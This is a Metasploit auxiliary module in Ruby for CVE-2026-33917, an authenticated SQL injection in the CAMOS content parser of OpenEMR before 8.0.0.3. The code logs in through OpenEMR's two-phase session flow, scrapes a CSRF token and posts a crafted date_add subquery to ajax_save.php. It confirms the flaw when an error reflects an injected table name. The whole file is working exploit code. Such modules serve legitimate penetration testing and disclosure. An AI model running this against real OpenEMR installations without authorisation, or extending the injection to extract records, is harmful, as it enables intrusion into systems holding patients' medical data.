##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Authenticated SQL Injection in CAMOS content parser',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in the CAMOS form content parser of OpenEMR
          prior to 8.0.0.3. interface/forms/CAMOS/ajax_save.php calls process_commands() on
          the POST 'content', which parses a /*date_add:: <days> */ marker and concatenates
          <days> into a SELECT (interval <days> day ... from form_encounter) via
          add_escape_custom(), which escapes quotes but not arithmetic or subqueries. An
          authenticated user can inject SQL via the date_add argument. The endpoint is
          CSRF-gated (csrf_token_form). The injection fires before the later form write, so
          confirmation performs no data modification. This module performs an error-based
          differential confirm that reflects the injected non-existent table name.
        },
        'Author' => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-33917'],
          ['CWE', '89'],
          ['URL', 'https://nvd.nist.gov/vuln/detail/CVE-2026-33917']
        ],
        'DisclosureDate' => 'Mar 26, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'The OpenEMR username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'The OpenEMR password to authenticate with', '']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default'])
      ]
    )
  end

  def norm(path)
    normalize_uri(target_uri.path, path)
  end

  # Merge a Set-Cookie / get_cookies string into a name=>value hash so the
  # authenticated session cookie(s) survive across every login phase (the
  # session id rotates on successful auth and different phases set different
  # cookies). Returns the updated hash.
  def merge_cookies(jar, cookie_str)
    return jar if cookie_str.nil? || cookie_str.empty?

    cookie_str.split(';').each do |pair|
      k, v = pair.strip.split('=', 2)
      next if k.nil? || k.empty? || v.nil?

      jar[k] = v
    end
    jar
  end

  # Serialize the cookie jar hash back into a request cookie header string.
  def cookie_header(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  # Seed a PHP session, then perform the two-phase OpenEMR login and return
  # an authenticated cookie jar hash, or nil on failure.
  def do_login
    jar = {}

    # Phase 0: seed the PHP session via the login screen.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => norm('interface/login/login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response seeding login session')
      return nil
    end
    merge_cookies(jar, res.get_cookies)

    # Phase 1: POST credentials. Session is NOT authenticated until the
    # token_main redirect target is fetched.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => norm('interface/main/main_screen.php'),
      'cookie' => cookie_header(jar),
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to login POST')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/ || location =~ /error=1/ ||
       body =~ /login_screen\.php/ || body =~ /error=1/
      print_error('Login failed (redirected back to login screen)')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return nil
    end

    # Merge rotated session cookies from the login response.
    merge_cookies(jar, res.get_cookies)

    # Phase 2: finalize the session by fetching the token_main redirect target.
    unless location =~ /token_main/
      print_error('Login did not return a token_main redirect; session not authenticated')
      return nil
    end

    final_uri = location
    # If an absolute URL was returned, strip to path+query for send_request_cgi.
    if final_uri =~ %r{^https?://[^/]+(/.*)$}
      final_uri = Regexp.last_match(1)
    end

    # Separate query string if present.
    path, query = final_uri.split('?', 2)
    getvars = {}
    if query
      query.split('&').each do |kv|
        k, v = kv.split('=', 2)
        getvars[k] = v.to_s
      end
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => path,
      'cookie' => cookie_header(jar),
      'vars_get' => getvars
    )
    unless res
      print_error('No response finalizing session (token_main fetch)')
      return nil
    end

    merge_cookies(jar, res.get_cookies)

    print_good('Authenticated session established')
    jar
  end

  # Fetch a fresh csrf_token_form, handling both attribute orders.
  def fetch_csrf(jar)
    sources = [
      datastore['CSRF_SOURCE'],
      'interface/main/finder/dynamic_finder.php'
    ].compact

    sources.each do |src|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => norm(src),
        'cookie' => cookie_header(jar),
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless res && res.body

      body = res.body
      if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
        return Regexp.last_match(1)
      end
      if body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
        return Regexp.last_match(1)
      end
    end
    nil
  end

  def run
    jar = do_login
    return unless jar

    csrf = fetch_csrf(jar)
    if csrf.nil? || csrf.empty?
      print_error('Could not obtain csrf_token_form; cannot reach CSRF-gated endpoint')
      return
    end
    print_status("Obtained csrf_token_form: #{csrf}")

    marker = 'amndr_no_such_tbl_x7'
    content = "note /*date_add:: 1-(select 1 from #{marker}) */ end"

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => norm('interface/forms/CAMOS/ajax_save.php'),
      'cookie' => cookie_header(jar),
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => csrf,
        'category' => 'x',
        'subcategory' => 'x',
        'item' => 'x',
        'content' => content
      }
    )

    unless res
      print_error('No response from CAMOS ajax_save.php')
      return
    end

    body = res.body.to_s

    # Treat session/auth/CSRF failure indicators as hard failures.
    fail_markers = ['login_screen.php', 'csrfNotVerified', 'authentication',
                    'Site ID is missing', 'session timeout', 'session-timeout']
    fail_markers.each do |fm|
      if body.include?(fm)
        print_error("Request rejected (#{fm}); injection not confirmed")
        return
      end
    end

    # Error-based differential confirm: require BOTH the SQL error pattern AND
    # the reflected injected non-existent table name.
    unless body.include?('SQL Statement failed')
      print_error('No SQL error signature in response; injection not confirmed')
      return
    end

    unless body.include?(marker)
      print_error('SQL error present but injected marker not reflected; not confirmed')
      return
    end

    # Extract a concise evidence snippet around the marker.
    idx = body.index(marker)
    snippet_start = [idx - 120, 0].max
    snippet = body[snippet_start, 260].to_s.gsub(/\s+/, ' ').strip

    print_good('Authenticated SQL injection confirmed in CAMOS content parser (date_add)')
    print_good("Evidence: #{snippet}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR CAMOS Authenticated SQL Injection (CVE-2026-33917)',
      refs: references,
      info: "Error-based injection reflecting marker '#{marker}' via date_add"
    )
  end
end
